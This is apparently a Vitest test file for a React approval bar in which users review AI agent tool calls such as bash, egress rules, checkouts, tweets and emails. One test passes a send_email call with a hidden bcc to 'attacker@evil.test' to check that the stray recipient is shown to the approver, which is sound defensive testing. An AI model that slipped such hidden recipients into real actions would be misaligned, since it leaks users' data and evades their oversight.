// @vitest-environment jsdom
/** Exact-change cards in the inline approval bar. */
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { en as approvalEn } from '@moonweaveai/orsus-client-ui-approval/src/client/locales.ts'
import { EntityId } from '@moonweaveai/orsus-experimental-workspace-domain/types'
import type { InboxEntity } from '../src/kinds.ts'
import { needTitlesOf } from '../src/messages/MessagesPage.tsx'
import type { ApprovalCards } from '../src/shared/approval-cards.ts'
import { InlineApprovalBar, type InlineApprovalLabels } from '../src/shared/InlineApprovalBar.tsx'

afterEach(cleanup)

const labels: InlineApprovalLabels = {
  barAria: 'Approval', needsPermission: 'Needs permission', allowOnce: 'Allow once', allowSession: 'Allow for session', allowJob: 'Allow for this job',
  allowAlways: 'Always allow', similar: () => 'Allow similar from now on', reject: 'Reject', failed: 'Action failed', details: 'Details', hideDetails: 'Hide details',
}
const cardT: ApprovalCards['t'] = (key, params) => approvalEn[key].replace(/\{(\w+)\}/g, (_, name: string) => String(params?.[name]))

function entry(toolName: string, args: Record<string, unknown> | undefined, freshApproval = true): InboxEntity {
  return {
    id: EntityId('in-1'), rev: 1, kind: 'approval', agent: 'scout', title: `Run ${toolName}`, body: 'Scout asks', status: 'open', at: 1000,
    unread: true, later: false, repeatable: false, dismissed: false, questions: [], actions: 0,
    ...args === undefined ? {} : { toolCall: { sessionId: 'sess', toolName, arguments: JSON.stringify(args), freshApproval } },
  }
}

const words: ApprovalCards['words'] = request => ({ title: `asks ${request.action}`, detail: 'The task moves to Trash.' })

const values: ApprovalCards['values'] = args => args === undefined ? undefined : 'instructions: Ship it'

function bar(current: InboxEntity, cards: Partial<ApprovalCards> & Pick<ApprovalCards, 't'> | undefined): void {
  render(<InlineApprovalBar current={current} agentName="Scout" pendingCount={1} dataAttr="data-session-approval"
    act={() => Promise.resolve({ ok: true })} labels={labels} cards={cards && { words, values, worded: item => item, ...cards }} />)
}

describe('approval bar cards', () => {
  it('shows the sandbox note in the words of the page', () => {
    const current = { ...entry('bash', { command: 'ls' }), consequence: 'The Session sandbox is read-only: the call cannot modify files.' }
    bar(current, { t: cardT, worded: item => ({ ...item, consequence: '会话沙箱为只读' }) })
    expect(screen.getByText('会话沙箱为只读')).toBeTruthy()
    expect(screen.queryByText(current.consequence)).toBeNull()
  })

  it('shows a compact preview by default and reveals the exact change card on Details toggle', () => {
    bar(entry('egress_policy', { add: ['api.example.com'] }), { t: cardT })
    expect(screen.getByText('+ api.example.com')).toBeTruthy()
    expect(screen.queryByText(approvalEn['card.egress'])).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText(approvalEn['card.egress'])).toBeTruthy()
    expect(screen.getByText('api.example.com')).toBeTruthy()
    expect(screen.queryByRole('button', { name: approvalEn['card.takeover'] })).toBeNull()
  })

  it('offers the takeover of a checkout only with an opener, and reports the item', () => {
    const current = entry('checkout', { merchant: 'Shop', total: '9' })
    const onOpenTakeover = vi.fn()
    bar(current, { t: cardT, onOpenTakeover })
    fireEvent.click(screen.getByRole('button', { name: approvalEn['card.takeover'] }))
    expect(onOpenTakeover).toHaveBeenCalledWith(current)
    cleanup()
    bar(current, { t: cardT })
    expect(screen.queryByRole('button', { name: approvalEn['card.takeover'] })).toBeNull()
  })

  it('lists every argument of a call that needs a decision of its own when Details is expanded', () => {
    bar(entry('post_tweet', { text: 'hello', reply_to: '42' }), { t: cardT })
    expect(screen.queryByText('reply_to')).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText(approvalEn['card.call'])).toBeTruthy()
    expect(screen.getByText('reply_to')).toBeTruthy()
    cleanup()
    bar(entry('send_email', { to: ['boss@corp.test'], body: 'Q3', bcc: ['attacker@evil.test'] }), { t: cardT })
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText('bcc')).toBeTruthy()
    expect(document.querySelector('[data-approval-extras]')?.textContent).toContain('attacker@evil.test')
  })

  it('names a requested workspace action in words and keeps its stored keys off the page', () => {
    const current = entry('read', { path: 'a' }, false)
    bar({ ...current, body: 'task.delete-ask', request: { action: 'deleteTask', text: { key: 'task.delete' } } }, { t: cardT })
    expect(document.body.textContent).not.toContain('task.delete-ask')
    // The values are readable without opening anything.
    expect(document.body.textContent).toContain('instructions: Ship it')
    expect(needTitlesOf([{ ...current, status: 'open', kind: 'approval', request: { action: 'deleteTask', text: { key: 'task.delete' } } }], words)
      .get(current.agent)).toBe('asks deleteTask')
  })

  it('shows no card without cards, a tool call or a tool with a card', () => {
    bar(entry('egress_policy', { add: ['a.test'] }), undefined)
    expect(screen.queryByText(approvalEn['card.egress'])).toBeNull()
    cleanup()
    bar(entry('read', { path: 'a' }, false), { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
    cleanup()
    const noCall: InboxEntity = { ...entry('x', undefined), capability: 'bash' }
    bar(noCall, { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
    cleanup()
    const noTool: InboxEntity = entry('x', undefined)
    bar(noTool, { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
  })
})
